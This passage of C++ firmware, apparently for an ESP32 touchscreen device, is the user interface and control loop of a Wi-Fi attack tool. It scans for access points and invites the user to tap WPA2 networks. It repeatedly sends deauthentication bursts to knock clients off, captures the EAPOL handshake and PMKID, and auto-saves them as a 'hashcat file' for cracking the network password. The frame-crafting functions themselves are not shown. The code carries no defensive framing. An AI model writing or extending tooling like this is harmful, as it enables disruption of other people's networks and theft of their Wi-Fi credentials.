    if (ceCurrentPage < 0) ceCurrentPage = 0;
    int startIdx = ceCurrentPage * CE_APS_PER_PAGE;
    int endIdx = startIdx + CE_APS_PER_PAGE;
    if (endIdx > apCount) endIdx = apCount;

    int lineH = 16;
    int listStartY = 76;
    int ssidMaxChars = 24;

    for (int i = startIdx; i < endIdx; i++) {
        int row = i - startIdx;
        int y = listStartY + (row * lineH);
        bool hasEAPOL = (apList[i].authMode >= 2);  // WIFI_AUTH_WPA_PSK
        uint16_t color = hasEAPOL ? C_MAGENTA : C_GUNMETAL;
        drawText(10, y, "", color, C_BLACK, 1);

        char truncSSID[26];
        strncpy(truncSSID, apList[i].ssid, ssidMaxChars);
        truncSSID[ssidMaxChars] = '\0';
        if (strlen(apList[i].ssid) == 0) {
            drawText(10, y, "[Hidden]", color, C_BLACK, 1);
        } else {
            drawText(10, y, truncSSID, color, C_BLACK, 1);
        }

        char chBuf[8];
        snprintf(chBuf, sizeof(chBuf), "%2d", apList[i].channel);
        drawText(162, y, chBuf, color, C_BLACK, 1);

        char rssiBuf[8];
        snprintf(rssiBuf, sizeof(rssiBuf), "%d", apList[i].rssi);
        drawText(185, y, rssiBuf, color, C_BLACK, 1);

        const char* enc = "?";
        switch (apList[i].authMode) {
            case 2: enc = "WPA";  break;   // WIFI_AUTH_WPA_PSK
            case 3: enc = "WPA2"; break;   // WIFI_AUTH_WPA2_PSK
            case 4: enc = "WPA2"; break;   // WIFI_AUTH_WPA_WPA2_PSK
            case 6: enc = "WPA3"; break;   // WIFI_AUTH_WPA3_PSK
            case 0: enc = "OPEN"; break;   // WIFI_AUTH_OPEN
            case 1: enc = "WEP";  break;   // WIFI_AUTH_WEP
            default: enc = "?"; break;
        }
        drawText(295, y, enc, color, C_BLACK, 1);
    }

    int navY = listStartY + (CE_APS_PER_PAGE * lineH) + 4;
    if (totalPages > 1) {
        if (ceCurrentPage > 0) {
            drawText(10, navY, "< Prev", C_HOTPINK, C_BLACK, 1);
        }
        char pgBuf[16];
        snprintf(pgBuf, sizeof(pgBuf), "Pg %d/%d", ceCurrentPage + 1, totalPages);
        int pgW = static_cast<int>(strlen(pgBuf)) * 6;
        drawText((320 - pgW) / 2, navY, pgBuf, C_GUNMETAL, C_BLACK, 1);
        if (ceCurrentPage < totalPages - 1) {
            drawText(320 - 46, navY, "Next >", C_HOTPINK, C_BLACK, 1);
        }
    } else {
        char cntBuf[48];
        snprintf(cntBuf, sizeof(cntBuf), "Found %d APs -- tap WPA2+ to capture", apCount);
        drawText(10, navY, cntBuf, C_GUNMETAL, C_BLACK, 1);
    }
}

static int checkAPListTouch() {
    uint16_t tx, ty;
    if (!getTouchPoint(&tx, &ty)) return -1;

    int listStartY = 76;
    int lineH = 16;
    int navY = listStartY + (CE_APS_PER_PAGE * lineH) + 4;
    int totalPages = (apCount + CE_APS_PER_PAGE - 1) / CE_APS_PER_PAGE;

    if (totalPages > 1 && ty >= (navY - 4) && ty <= (navY + 16)) {
        delayMs(200);
        if (tx < 320 / 3 && ceCurrentPage > 0) return -2;
        if (tx > (320 * 2 / 3) && ceCurrentPage < totalPages - 1) return -3;
        return -1;
    }

    if (ty < listStartY || ty >= navY) return -1;
    int row = (ty - listStartY) / lineH;
    if (row < 0 || row >= CE_APS_PER_PAGE) return -1;
    int index = row + (ceCurrentPage * CE_APS_PER_PAGE);
    if (index >= apCount) return -1;
    if (apList[index].authMode < 2) return -1;  // WIFI_AUTH_WPA_PSK

    delayMs(200);
    return index;
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// UI: CAPTURE SCREEN
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

#define CE_DEAUTH_X  10
#define CE_DEAUTH_Y  (240 - 52)
#define CE_DEAUTH_W  100
#define CE_DEAUTH_H  32
#define CE_SAVE_X    (CE_DEAUTH_X + CE_DEAUTH_W + 10)
#define CE_SAVE_Y    (240 - 52)
#define CE_SAVE_W    100
#define CE_SAVE_H    32

static void drawCaptureScreen() {
    fillScreen(C_BLACK);
    drawStatusBar();
    drawGlitchText(55, apList[selectedAP].ssid);
    drawLine(0, 58, 320, 58, C_MAGENTA);

    drawRoundRect(5, 62, 300, 30, 6, C_MAGENTA);
    drawText(10, 67, "CH:", C_HOTPINK, C_BLACK, 1);
    char chBuf[8];
    snprintf(chBuf, sizeof(chBuf), "%d", apList[selectedAP].channel);
    drawText(30, 67, chBuf, C_MAGENTA, C_BLACK, 1);

    drawText(55, 67, "BSSID:", C_HOTPINK, C_BLACK, 1);
    char macBuf[20];
    snprintf(macBuf, sizeof(macBuf), "%02X:%02X:%02X:%02X:%02X:%02X",
             apList[selectedAP].bssid[0], apList[selectedAP].bssid[1],
             apList[selectedAP].bssid[2], apList[selectedAP].bssid[3],
             apList[selectedAP].bssid[4], apList[selectedAP].bssid[5]);
    drawText(100, 67, macBuf, C_MAGENTA, C_BLACK, 1);

    drawText(10, 80, "RSSI:", C_HOTPINK, C_BLACK, 1);
    char rssiBuf[8];
    snprintf(rssiBuf, sizeof(rssiBuf), "%d", apList[selectedAP].rssi);
    drawText(40, 80, rssiBuf, C_MAGENTA, C_BLACK, 1);

    drawText(10, 100, "HANDSHAKE:", C_HOTPINK, C_BLACK, 1);
    drawText(10, 128, "PMKID:", C_HOTPINK, C_BLACK, 1);
    drawText(10, 156, "PACKETS:", C_HOTPINK, C_BLACK, 1);
    drawText(10, 170, "EAPOL:", C_HOTPINK, C_BLACK, 1);
    drawText(10, 184, "TIME:", C_HOTPINK, C_BLACK, 1);
    drawLine(5, 198, 300, 198, C_MAGENTA);
    drawText(10, 205, "STATUS:", C_HOTPINK, C_BLACK, 1);
    drawLine(5, CE_DEAUTH_Y - 10, 300, CE_DEAUTH_Y - 10, C_MAGENTA);

    drawRoundRect(CE_DEAUTH_X, CE_DEAUTH_Y, CE_DEAUTH_W, CE_DEAUTH_H, 6, C_HOTPINK);
    drawRoundRect(CE_DEAUTH_X + 1, CE_DEAUTH_Y + 1, CE_DEAUTH_W - 2, CE_DEAUTH_H - 2, 5, C_HOTPINK);
    drawMonoIcon(CE_DEAUTH_X + 8, CE_DEAUTH_Y + 8, bitmap_icon_skull_wifi, C_HOTPINK);
    drawText(CE_DEAUTH_X + 30, CE_DEAUTH_Y + 12, "DEAUTH", C_HOTPINK, C_BLACK, 1);

    drawRoundRect(CE_SAVE_X, CE_SAVE_Y, CE_SAVE_W, CE_SAVE_H, 6, C_GUNMETAL);
    drawMonoIcon(CE_SAVE_X + 8, CE_SAVE_Y + 8, bitmap_icon_sdcard, C_GUNMETAL);
    drawText(CE_SAVE_X + 30, CE_SAVE_Y + 12, "SAVE", C_GUNMETAL, C_BLACK, 1);
}

static void updateCaptureDisplay() {
    drawText(10, 97, "", C_BLACK, C_BLACK, 1);  // clear handshake area

    int hsY = 97;
    fillRect(85, hsY, 150, 16, C_BLACK);
    int mx = 85;
    int mboxW = 30;
    int mboxGap = 35;
    uint16_t m1c = hasMsg1 ? C_MAGENTA : C_GUNMETAL;
    uint16_t m2c = hasMsg2 ? C_MAGENTA : C_GUNMETAL;
    uint16_t m3c = hasMsg3 ? C_MAGENTA : C_GUNMETAL;
    uint16_t m4c = hasMsg4 ? C_MAGENTA : C_GUNMETAL;

    drawRect(mx, hsY + 1, mboxW, 14, m1c);
    drawText(mx + 6, hsY + 3, "M1", m1c, C_BLACK, 1);
    mx += mboxGap;
    drawRect(mx, hsY + 1, mboxW, 14, m2c);
    drawText(mx + 6, hsY + 3, "M2", m2c, C_BLACK, 1);
    mx += mboxGap;
    drawRect(mx, hsY + 1, mboxW, 14, m3c);
    drawText(mx + 6, hsY + 3, "M3", m3c, C_BLACK, 1);
    mx += mboxGap;
    drawRect(mx, hsY + 1, mboxW, 14, m4c);
    drawText(mx + 6, hsY + 3, "M4", m4c, C_BLACK, 1);

    if (hasHandshake) {
        fillRect(85, 113, 150, 10, C_BLACK);
        drawText(85, 113, "CAPTURED!", C_MAGENTA, C_BLACK, 1);
    }

    fillRect(55, 125, 180, 16, C_BLACK);
    drawText(55, 128, "", C_MAGENTA, C_BLACK, 1);
    if (hasPMKID) {
        drawText(55, 128, "FOUND!", C_MAGENTA, C_BLACK, 1);
        char pmkidPreview[17];
        bytesToHex(pmkidBytes, 8, pmkidPreview);
        drawText(105, 128, pmkidPreview, C_GUNMETAL, C_BLACK, 1);
    } else {
        drawText(55, 128, "Waiting...", C_GUNMETAL, C_BLACK, 1);
    }

    fillRect(65, 153, 170, 40, C_BLACK);
    char pkBuf[16];
    snprintf(pkBuf, sizeof(pkBuf), "%u", packetCount);
    drawText(65, 156, pkBuf, C_MAGENTA, C_BLACK, 1);
    snprintf(pkBuf, sizeof(pkBuf), "%u", eapolCount);
    drawText(65, 170, pkBuf, C_MAGENTA, C_BLACK, 1);

    unsigned long elapsed = (millisNow() - captureStartTime) / 1000;
    char timeBuf[16];
    snprintf(timeBuf, sizeof(timeBuf), "%lum %lus", elapsed / 60, elapsed % 60);
    drawText(65, 184, timeBuf, C_MAGENTA, C_BLACK, 1);

    int statusAreaY = 200;
    int statusAreaH = CE_DEAUTH_Y - 10 - statusAreaY;
    fillRect(5, statusAreaY, 300, statusAreaH, C_BLACK);

    if (hasPMKID && hasHandshake) {
        drawText(10, 220, "PMKID + Handshake captured!", C_MAGENTA, C_BLACK, 1);
        drawText(10, 234, "Tap SAVE for hashcat file", C_MAGENTA, C_BLACK, 1);
    } else if (hasPMKID) {
        drawText(10, 220, "PMKID captured!", C_MAGENTA, C_BLACK, 1);
        drawText(10, 234, "Tap SAVE or wait for handshake", C_MAGENTA, C_BLACK, 1);
    } else if (hasHandshake) {
        drawText(10, 220, "Handshake captured!", C_MAGENTA, C_BLACK, 1);
        drawText(10, 234, "Tap SAVE for hashcat file", C_MAGENTA, C_BLACK, 1);
    } else if (deauthRunning) {
        uint16_t color = gradientColors[deauthAnimFrame % GRADIENT_COUNT];
        drawMonoIcon(10, 205, skullFrames[deauthAnimFrame % SKULL_FRAME_COUNT], color);
        drawText(32, 207, "DEAUTHING", color, C_BLACK, 2);
        char burstBuf[48];
        snprintf(burstBuf, sizeof(burstBuf), "CH:%d  %d frames/burst",
                 apList[selectedAP].channel, CE_DEAUTH_BURST);
        drawText(32, 228, burstBuf, C_GUNMETAL, C_BLACK, 1);
        int dotX = 10;
        for (int d = 0; d < GRADIENT_COUNT; d++) {
            uint16_t dc = (d <= deauthAnimFrame % GRADIENT_COUNT) ? gradientColors[d] : C_GUNMETAL;
            fillRect(dotX + (d * 12), 244, 3, 3, dc);
        }
        deauthAnimFrame++;
    } else if (eapolCount > 0) {
        drawText(10, 220, "EAPOL frames detected...", C_VIOLET, C_BLACK, 1);
        drawText(10, 234, "Waiting for full handshake", C_VIOLET, C_BLACK, 1);
    } else {
        if (blinkState) {
            drawText(10, 220, "Listening...", C_GUNMETAL, C_BLACK, 1);
        } else {
            drawText(10, 220, "Tap DEAUTH to force reauth", C_GUNMETAL, C_BLACK, 1);
        }
    }

    if ((hasPMKID || hasHandshake) && !savedPMKID && !savedHandshake) {
        drawRoundRect(CE_SAVE_X, CE_SAVE_Y, CE_SAVE_W, CE_SAVE_H, 6, C_MAGENTA);
        drawRoundRect(CE_SAVE_X + 1, CE_SAVE_Y + 1, CE_SAVE_W - 2, CE_SAVE_H - 2, 5, C_MAGENTA);
        drawMonoIcon(CE_SAVE_X + 8, CE_SAVE_Y + 8, bitmap_icon_sdcard, C_MAGENTA);
        drawText(CE_SAVE_X + 30, CE_SAVE_Y + 12, "SAVE", C_MAGENTA, C_BLACK, 1);
    } else if (savedPMKID || savedHandshake) {
        drawRoundRect(CE_SAVE_X, CE_SAVE_Y, CE_SAVE_W, CE_SAVE_H, 6, C_MAGENTA);
        drawMonoIcon(CE_SAVE_X + 8, CE_SAVE_Y + 8, bitmap_icon_save, C_MAGENTA);
        drawText(CE_SAVE_X + 30, CE_SAVE_Y + 12, "SAVED", C_MAGENTA, C_BLACK, 1);
    }
}

static bool isDeauthTapped() {
    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        if (tx >= CE_DEAUTH_X && tx <= CE_DEAUTH_X + CE_DEAUTH_W &&
            ty >= CE_DEAUTH_Y && ty <= CE_DEAUTH_Y + CE_DEAUTH_H) {
            delayMs(200);
            return true;
        }
    }
    return false;
}

static bool isSaveTapped() {
    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        if (tx >= CE_SAVE_X && tx <= CE_SAVE_X + CE_SAVE_W &&
            ty >= CE_SAVE_Y && ty <= CE_SAVE_Y + CE_SAVE_H) {
            delayMs(200);
            return true;
        }
    }
    return false;
}

static bool isECBackTapped() {
    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        if (ty >= (40 - 2) && ty <= (72 + 4) && tx >= 10 && tx < 30) {
            delayMs(150);
            return true;
        }
    }
    return false;
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// PUBLIC API
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

void CollectionsEap::setup() {
    currentPhase = PHASE_SCAN;
    exitRequested = false;
    selectedAP = -1;
    ceCurrentPage = 0;
    apCount = 0;
    packetCount = 0;
    eapolCount = 0;
    hasMsg1 = hasMsg2 = hasMsg3 = hasMsg4 = false;
    hasPMKID = hasHandshake = false;
    savedPMKID = savedHandshake = false;
    notifiedCapture = false;
    deauthRunning = false;
    deauthAnimFrame = 0;
    lastDeauthSend = 0;
    scanReturnTime = 0;
    msg1Len = msg2Len = beaconLen = 0;
    memset(pmkidBytes, 0, sizeof(pmkidBytes));
    memset(anonceBytes, 0, sizeof(anonceBytes));
    memset(micBytes, 0, sizeof(micBytes));
    memset(staMAC, 0, sizeof(staMAC));

    initSD();

    drawScanScreen();
    runAPScan();
    drawAPList();
}

void CollectionsEap::loop() {
    if (exitRequested) return;

    uint16_t tx, ty;
    bool touched = getTouchPoint(&tx, &ty);
    (void)tx; (void)ty;

    if (touched && (isECBackTapped())) {
        ESP_LOGI(kTag, "BACK FIRED phase=%d", (int)currentPhase);
        if (currentPhase == PHASE_CAPTURE) {
            ESP_LOGI(kTag, "CAPTURE->SCAN transition starting");
            if ((hasPMKID || hasHandshake) && !savedPMKID && !savedHandshake) {
                saveCaptures();
            }
            deauthRunning = false;
            notifiedCapture = false;
            wifiFullDeinit();
            currentPhase = PHASE_SCAN;
            ceCurrentPage = 0;
            packetCount = 0;
            eapolCount = 0;
            hasMsg1 = hasMsg2 = hasMsg3 = hasMsg4 = false;
            hasPMKID = hasHandshake = false;
            savedPMKID = savedHandshake = false;
            msg1Len = msg2Len = beaconLen = 0;
            drawScanScreen();
            ESP_LOGI(kTag, "runAPScan starting...");
            runAPScan();
            ESP_LOGI(kTag, "runAPScan done, found %d APs", apCount);
            drawAPList();
            scanReturnTime = millisNow();
            waitForTouchRelease();
            ESP_LOGI(kTag, "waitForTouchRelease done, returning to scan loop");
            return;
        }
        if (scanReturnTime > 0 && (millisNow() - scanReturnTime < 1000)) {
            ESP_LOGI(kTag, "EXIT BLOCKED — only %lum since scan return",
                     millisNow() - scanReturnTime);
            return;
        }
        ESP_LOGI(kTag, "SCAN->EXIT");
        exitRequested = true;
        return;
    }

    if (currentPhase == PHASE_SCAN) {
        int tapped = checkAPListTouch();
        if (tapped == -2) {
            ceCurrentPage--;
            drawAPList();
            waitForTouchRelease();
            return;
        }
        if (tapped == -3) {
            ceCurrentPage++;
            drawAPList();
            waitForTouchRelease();
            return;
        }
        if (tapped >= 0) {
            ESP_LOGI(kTag, "AP selected: %d '%s' auth=%d ch=%d",
                     tapped, apList[tapped].ssid, apList[tapped].authMode, apList[tapped].channel);
            selectedAP = tapped;
            currentPhase = PHASE_CAPTURE;
            captureStartTime = millisNow();
            initPromiscuous();
            drawCaptureScreen();
            updateCaptureDisplay();
        }
    } else {
        if (isDeauthTapped()) {
            deauthRunning = !deauthRunning;
            ESP_LOGI(kTag, "DEAUTH %s", deauthRunning ? "STARTED" : "STOPPED");
            fillRoundRect(CE_DEAUTH_X + 2, CE_DEAUTH_Y + 2, CE_DEAUTH_W - 4, CE_DEAUTH_H - 4, 4, C_BLACK);
            if (deauthRunning) {
                drawRoundRect(CE_DEAUTH_X, CE_DEAUTH_Y, CE_DEAUTH_W, CE_DEAUTH_H, 6, C_MAGENTA);
                drawRoundRect(CE_DEAUTH_X + 1, CE_DEAUTH_Y + 1, CE_DEAUTH_W - 2, CE_DEAUTH_H - 2, 5, C_MAGENTA);
                fillRoundRect(CE_DEAUTH_X + 2, CE_DEAUTH_Y + 2, CE_DEAUTH_W - 4, CE_DEAUTH_H - 4, 4, C_MAGENTA);
                drawMonoIcon(CE_DEAUTH_X + 8, CE_DEAUTH_Y + 8, bitmap_icon_skull_wifi, C_BLACK);
                drawText(CE_DEAUTH_X + 30, CE_DEAUTH_Y + 12, "STOP", C_BLACK, C_MAGENTA, 1);
                lastDeauthSend = 0;
            } else {
                drawRoundRect(CE_DEAUTH_X, CE_DEAUTH_Y, CE_DEAUTH_W, CE_DEAUTH_H, 6, C_HOTPINK);
                drawRoundRect(CE_DEAUTH_X + 1, CE_DEAUTH_Y + 1, CE_DEAUTH_W - 2, CE_DEAUTH_H - 2, 5, C_HOTPINK);
                drawMonoIcon(CE_DEAUTH_X + 8, CE_DEAUTH_Y + 8, bitmap_icon_skull_wifi, C_HOTPINK);
                drawText(CE_DEAUTH_X + 30, CE_DEAUTH_Y + 12, "DEAUTH", C_HOTPINK, C_BLACK, 1);
            }
            delayMs(200);
        }

        if (deauthRunning && (millisNow() - lastDeauthSend >= CE_DEAUTH_INTERVAL)) {
            sendDeauth();
            lastDeauthSend = millisNow();
        }

        if (isSaveTapped() && (hasPMKID || hasHandshake)) {
            saveCaptures();
            fillRoundRect(CE_SAVE_X + 2, CE_SAVE_Y + 2, CE_SAVE_W - 4, CE_SAVE_H - 4, 4, C_MAGENTA);
            drawMonoIcon(CE_SAVE_X + 8, CE_SAVE_Y + 8, bitmap_icon_save, C_BLACK);
            drawText(CE_SAVE_X + 30, CE_SAVE_Y + 12, "SAVED!", C_BLACK, C_MAGENTA, 1);
            delayMs(500);
            savedPMKID = false;
            savedHandshake = false;
            notifiedCapture = false;
            fillRoundRect(CE_SAVE_X + 2, CE_SAVE_Y + 2, CE_SAVE_W - 4, CE_SAVE_H - 4, 4, C_BLACK);
            drawRoundRect(CE_SAVE_X, CE_SAVE_Y, CE_SAVE_W, CE_SAVE_H, 6, C_MAGENTA);
            drawRoundRect(CE_SAVE_X + 1, CE_SAVE_Y + 1, CE_SAVE_W - 2, CE_SAVE_H - 2, 5, C_MAGENTA);
            drawMonoIcon(CE_SAVE_X + 8, CE_SAVE_Y + 8, bitmap_icon_sdcard, C_MAGENTA);
            drawText(CE_SAVE_X + 30, CE_SAVE_Y + 12, "SAVE", C_MAGENTA, C_BLACK, 1);
        }

        if ((hasPMKID || hasHandshake) && !notifiedCapture) {
            notifiedCapture = true;
            ESP_LOGI(kTag, "*** CAPTURE DETECTED — auto-saving ***");
            saveCaptures();

            int alertY = 200;
            int alertH = CE_DEAUTH_Y - 10 - alertY;
            for (int flash = 0; flash < 4; flash++) {
                fillRect(5, alertY, 300, alertH, (flash % 2) ? C_BLACK : C_MAGENTA);
                if (hasPMKID && hasHandshake) {
                    drawText(15, 207, "PMKID +", C_MAGENTA, C_BLACK, 2);
                    drawText(15, 228, "HANDSHAKE!", C_MAGENTA, C_BLACK, 2);
                } else if (hasPMKID) {
                    drawText(30, 215, "PMKID!", C_MAGENTA, C_BLACK, 2);
                } else {
                    drawText(15, 215, "HANDSHAKE!", C_MAGENTA, C_BLACK, 2);
                }
                delayMs(250);
            }

            fillRoundRect(CE_SAVE_X + 2, CE_SAVE_Y + 2, CE_SAVE_W - 4, CE_SAVE_H - 4, 4, C_MAGENTA);
            drawMonoIcon(CE_SAVE_X + 8, CE_SAVE_Y + 8, bitmap_icon_save, C_BLACK);
            drawText(CE_SAVE_X + 30, CE_SAVE_Y + 12, "SAVED", C_BLACK, C_MAGENTA, 1);
            delayMs(500);

            savedPMKID = false;
            savedHandshake = false;
            fillRoundRect(CE_SAVE_X + 2, CE_SAVE_Y + 2, CE_SAVE_W - 4, CE_SAVE_H - 4, 4, C_BLACK);
            drawRoundRect(CE_SAVE_X, CE_SAVE_Y, CE_SAVE_W, CE_SAVE_H, 6, C_MAGENTA);
            drawRoundRect(CE_SAVE_X + 1, CE_SAVE_Y + 1, CE_SAVE_W - 2, CE_SAVE_H - 2, 5, C_MAGENTA);
            drawMonoIcon(CE_SAVE_X + 8, CE_SAVE_Y + 8, bitmap_icon_sdcard, C_MAGENTA);
            drawText(CE_SAVE_X + 30, CE_SAVE_Y + 12, "SAVE", C_MAGENTA, C_BLACK, 1);
            updateCaptureDisplay();
        }

        if (millisNow() - lastBlink >= CE_BLINK_MS) {
            blinkState = !blinkState;
            lastBlink = millisNow();
        }

        if (millisNow() - lastDisplayUpdate >= CE_DISPLAY_MS) {
            updateCaptureDisplay();
            lastDisplayUpdate = millisNow();
        }
    }

    delayMs(10);
}

bool CollectionsEap::isExitRequested() {
    return exitRequested;
}

void CollectionsEap::cleanup() {
    if (currentPhase == PHASE_CAPTURE) {
        if ((hasPMKID || hasHandshake) && !savedPMKID && !savedHandshake) {
            saveCaptures();
        }
        stopPromiscuous();
    }
    wifiFullDeinit();
    exitRequested = false;
    currentPhase = PHASE_SCAN;
    ceCurrentPage = 0;
    deauthRunning = false;
    deauthAnimFrame = 0;
    lastDeauthSend = 0;
    savedPMKID = false;
    savedHandshake = false;
    notifiedCapture = false;
}

}  // namespace CollectionsEap
